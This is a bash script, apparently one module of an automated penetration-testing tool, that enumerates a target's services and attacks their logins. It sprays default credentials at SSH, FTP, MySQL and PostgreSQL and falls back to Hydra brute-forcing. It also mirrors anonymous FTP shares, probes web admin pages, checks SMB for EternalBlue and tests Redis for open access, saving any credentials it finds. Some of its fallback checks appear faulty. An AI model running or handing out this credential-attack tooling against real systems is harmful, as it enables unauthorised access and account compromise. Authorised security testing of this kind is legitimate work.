#!/usr/bin/env bash
# phase_enum.sh - Service enumeration & brute-forcing
run_enumeration() {
    section "PHASE 2 — SERVICE ENUMERATION"
    CREDS_FILE="$RESULTS_DIR/credentials.txt"
    : > "$CREDS_FILE"

    try_brute() {
        local svc="$1" target_str="$2"
        [ "$SKIP_BRUTE" -eq 1 ] && { warn "Brute-force skipped."; return; }
        ! command -v hydra &>/dev/null && { warn "Hydra missing."; return; }
        warn "Default creds failed. Running Hydra on $svc..."
        hydra -L "$USER_LIST" -P "$FAST_WORDLIST" -t 4 -f -o "$RESULTS_DIR/${svc,,}_hydra.txt" "$target_str" 2>/dev/null || true
        if grep -q "login:" "$RESULTS_DIR/${svc,,}_hydra.txt" 2>/dev/null; then
            found "$svc credentials found!"
            cat "$RESULTS_DIR/${svc,,}_hydra.txt" >> "$CREDS_FILE"
        else warn "Hydra found no $svc credentials."; fi
    }

    # SSH
    if port_open 22; then
        section "SSH — Port 22"
        for PAIR in root:root root:toor root:password admin:admin user:user kali:kali ubuntu:ubuntu; do
            U="${PAIR%%:*}"; P="${PAIR##*:}"
            echo -n "  Trying $U:$P ... "
            RESULT=$(sshpass -p "$P" ssh -o StrictHostKeyChecking=no -o ConnectTimeout="$CONNECT_TIMEOUT" -o BatchMode=yes "$U@$TARGET" "echo __OK__" 2>/dev/null || true)
            if [[ "$RESULT" == *"__OK__"* ]]; then success "SSH LOGIN: $U:$P"; echo "SSH $U:$P" >> "$CREDS_FILE"; break; else echo "failed"; fi
        done
        [ $? -ne 0 ] && try_brute "SSH" "ssh://$TARGET"
    fi

    # FTP
    if port_open 21; then
        section "FTP — Port 21"
        mkdir -p "$RESULTS_DIR/ftp_download"
        ANON=$(curl -s --connect-timeout "$CONNECT_TIMEOUT" "ftp://$TARGET/" --user "anonymous:anonymous" -l 2>/dev/null)
        if [ $? -eq 0 ] && [ -n "$ANON" ]; then
            success "Anonymous FTP works!"
            echo "FTP anonymous:anonymous" >> "$CREDS_FILE"
            wget -q -m "ftp://anonymous:anonymous@$TARGET/" -P "$RESULTS_DIR/ftp_download" 2>/dev/null || true
        else
            for PAIR in admin:admin ftp:ftp root:root; do
                U="${PAIR%%:*}"; P="${PAIR##*:}"
                RES=$(curl -s --connect-timeout "$CONNECT_TIMEOUT" "ftp://$TARGET/" --user "$U:$P" -l 2>/dev/null)
                [ $? -eq 0 ] && { success "FTP LOGIN: $U:$P"; echo "FTP $U:$P" >> "$CREDS_FILE"; break; }
            done
            [ $? -ne 0 ] && try_brute "FTP" "ftp://$TARGET"
        fi
    fi

    # HTTP/HTTPS
    for PORT in 80 443 8080 8443; do
        if port_open "$PORT"; then
            PROTO="http"; [[ "$PORT" == "443" || "$PORT" == "8443" ]] && PROTO="https"
            BASE_URL="$PROTO://$TARGET:$PORT"
            section "Web Server — ${PROTO^^} Port $PORT"
            curl -sk --connect-timeout "$CONNECT_TIMEOUT" "$BASE_URL/robots.txt" -o "$RESULTS_DIR/robots_${PORT}.txt" 2>/dev/null || true
            run_if_exists gobuster dir -u "$BASE_URL" -w /usr/share/wordlists/dirb/common.txt -o "$RESULTS_DIR/gobuster_${PORT}.txt" -t 30 -q --no-error 2>/dev/null || true
            run_if_exists nikto -h "$BASE_URL" -o "$RESULTS_DIR/nikto_${PORT}.txt" -Format txt 2>/dev/null || true
            for P in /login /admin /wp-login.php /console /phpmyadmin /manager; do
                STATUS=$(curl -sk -o /dev/null -w "%{http_code}" --connect-timeout "$CONNECT_TIMEOUT" "$BASE_URL$P" 2>/dev/null || echo "000")
                [[ "$STATUS" =~ ^(200|301|302|401|403)$ ]] && { found "$BASE_URL$P [HTTP $STATUS]"; echo "$BASE_URL$P [HTTP $STATUS]" >> "$RESULTS_DIR/login_pages_${PORT}.txt"; }
            done
        fi
    done

    # SMB
    if port_open 445; then
        section "SMB — Port 445"
        run_if_exists enum4linux -a "$TARGET" > "$RESULTS_DIR/smb_enum.txt" 2>/dev/null || true
        run_if_exists smbclient -L "//$TARGET" -N > "$RESULTS_DIR/smb_shares.txt" 2>/dev/null || true
        nmap -p 445 --script smb-vuln-ms17-010 "$TARGET" -oN "$RESULTS_DIR/smb_eternalblue.txt" 2>/dev/null || true
        grep -i "VULNERABLE" "$RESULTS_DIR/smb_eternalblue.txt" 2>/dev/null && found "Target may be vulnerable to EternalBlue!" || true
    fi

    # DBs & Cache
    if port_open 3306; then
        section "MySQL — Port 3306"
        for PASS in "" "root" "password" "mysql" "123456"; do
            RESULT=$(mysql -h "$TARGET" -u root -p"$PASS" --connect-timeout="$CONNECT_TIMEOUT" -e "show databases;" 2>/dev/null || true)
            [ -n "$RESULT" ] && { success "MySQL LOGIN: root:${PASS:-<empty>}"; echo "MySQL root:${PASS:-<empty>}" >> "$CREDS_FILE"; break; }
        done
    fi
    if port_open 5432; then
        section "PostgreSQL — Port 5432"
        for PASS in "" "postgres" "password" "admin"; do
            RESULT=$(PGPASSWORD="$PASS" psql -h "$TARGET" -U postgres -c "\l" 2>/dev/null || true)
            [ -n "$RESULT" ] && { success "PostgreSQL LOGIN: postgres:${PASS:-<empty>}"; echo "PostgreSQL postgres:${PASS:-<empty>}" >> "$CREDS_FILE"; break; }
        done
    fi
    if port_open 6379; then
        section "Redis — Port 6379"
        [ "$(redis-cli -h "$TARGET" ping 2>/dev/null)" == "PONG" ] && { found "Redis open without auth!"; echo "Redis unauthenticated" >> "$CREDS_FILE"; redis-cli -h "$TARGET" INFO server > "$RESULTS_DIR/redis_info.txt" 2>/dev/null || true; }
    fi
}